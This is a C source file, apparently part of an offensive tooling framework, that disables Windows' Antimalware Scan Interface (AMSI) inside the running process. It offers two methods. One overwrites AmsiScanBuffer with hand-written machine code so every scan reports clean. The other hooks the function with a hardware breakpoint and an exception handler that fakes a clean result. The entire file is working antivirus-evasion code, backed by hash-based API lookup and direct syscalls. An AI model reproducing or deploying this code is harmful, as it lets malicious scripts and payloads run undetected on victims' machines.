#include "Windows.h"
#include "arsenal/amsi.h"
#include "hook_context.h"
#include "config.h"
#include "lib/hashing.h"
#include "lib/winapi.h"
#include "lib/hooks.h"
#include "lib/syscalls.h"
#include "lib/cstdlib.h"
#include "lib/hwbp.h"
#include "lib/log.h"

#if AMSI != AMSI_NONE
static PVOID ResolveAmsiScanBuffer(void) {
    HMODULE amsi = xGetModuleHandleByHash(AMSI_HASH);
    if (amsi == NULL) amsi = _LoadLibraryW(L"amsi.dll");
    if (amsi == NULL) return NULL;
    return xGetProcAddressByHash(amsi, AMSISCANBUFFER_HASH);
}
#endif

#if AMSI == AMSI_PATCH
Result RemoveAMSI(PInstance inst) {
    (void)inst;
    DINFO("Removing AMSI using function patching...");

    PBYTE patch_location = (PBYTE)ResolveAmsiScanBuffer();
    if (patch_location == NULL) return RESULT_APP("failed to resolve AmsiScanBuffer");

    // Write AMSI_RESULT_CLEAN to the sixth argument, return S_OK.
    BYTE patch[] = {
        0x48, 0x8b, 0x44, 0x24, 0x30,       // mov rax, [rsp+30h]
        0xc7, 0x00, 0x00, 0x00, 0x00, 0x00, // mov dword ptr [rax], 0
        0x31, 0xc0,                         // xor eax, eax
        0xc3                                // ret
    };
    SIZE_T size = sizeof(patch);
    ULONG old_prot = 0;
    NTSTATUS nt = 0;
    PVOID region = patch_location;

    nt = NtProtectVirtualMemory(
        xGetCurrentProcess(), &region, &size, PAGE_READWRITE, &old_prot
    );
    if (nt != 0) return RESULT_NTAPI(nt, "NtProtectVirtualMemory");

    mem_cpy(patch_location, patch, sizeof(patch));

    region = patch_location;
    size = sizeof(patch);
    nt = NtProtectVirtualMemory(
        xGetCurrentProcess(), &region, &size, old_prot, &old_prot
    );
    if (nt != 0) return RESULT_NTAPI(nt, "NtProtectVirtualMemory");

    return RESULT_OK;
}
#elif AMSI == AMSI_PATCHLESS
static LONG CALLBACK AmsiScanBufferHook(PEXCEPTION_POINTERS exception) {
    if (exception == NULL || exception->ContextRecord == NULL ||
        exception->ExceptionRecord == NULL ||
        exception->ExceptionRecord->ExceptionCode != STATUS_SINGLE_STEP) {
        return EXCEPTION_CONTINUE_SEARCH;
    }

    PVOID scan_buffer = ResolveAmsiScanBuffer();
    PCONTEXT context = exception->ContextRecord;
    if ((PVOID)(ULONG_PTR)context->Rip != scan_buffer) {
        return EXCEPTION_CONTINUE_SEARCH;
    }

    DINFO("AMSI scan blocked");
    PULONG result = *(PULONG *)(context->Rsp + 0x30);
    if (result != NULL) *result = 0;
    context->Rax = 0;
    context->Rip = *(ULONG_PTR *)context->Rsp;
    context->Rsp += sizeof(PVOID);
    return EXCEPTION_CONTINUE_EXECUTION;
}

Result RemoveAMSI(PInstance inst) {
    (void)inst;
    DINFO("Removing AMSI using a hardware breakpoint...");

    PVOID scan_buffer = ResolveAmsiScanBuffer();
    if (scan_buffer == NULL) return RESULT_APP("failed to resolve AmsiScanBuffer");

    HwbpHook scan_buffer_hook = {0};
    Result result = hwbp_enable_thread_propagation();
    if (RESULT_FAILED(result)) return result;

    result = hwbp_hook(scan_buffer, AmsiScanBufferHook, &scan_buffer_hook);
    if (RESULT_FAILED(result)) {
        hwbp_disable_thread_propagation();
        return result;
    }

    return RESULT_OK;
}
#else
Result RemoveAMSI(PInstance inst) {
    (void)inst;
    return RESULT_OK;
}
#endif

Result amsi_initialize_hook(const HookContext *ctx) {
    Result result = RemoveAMSI(ctx->instance);
    if (RESULT_FAILED(result)) DLOG_RESULT(result, "RemoveAMSI");
    return RESULT_OK;
}
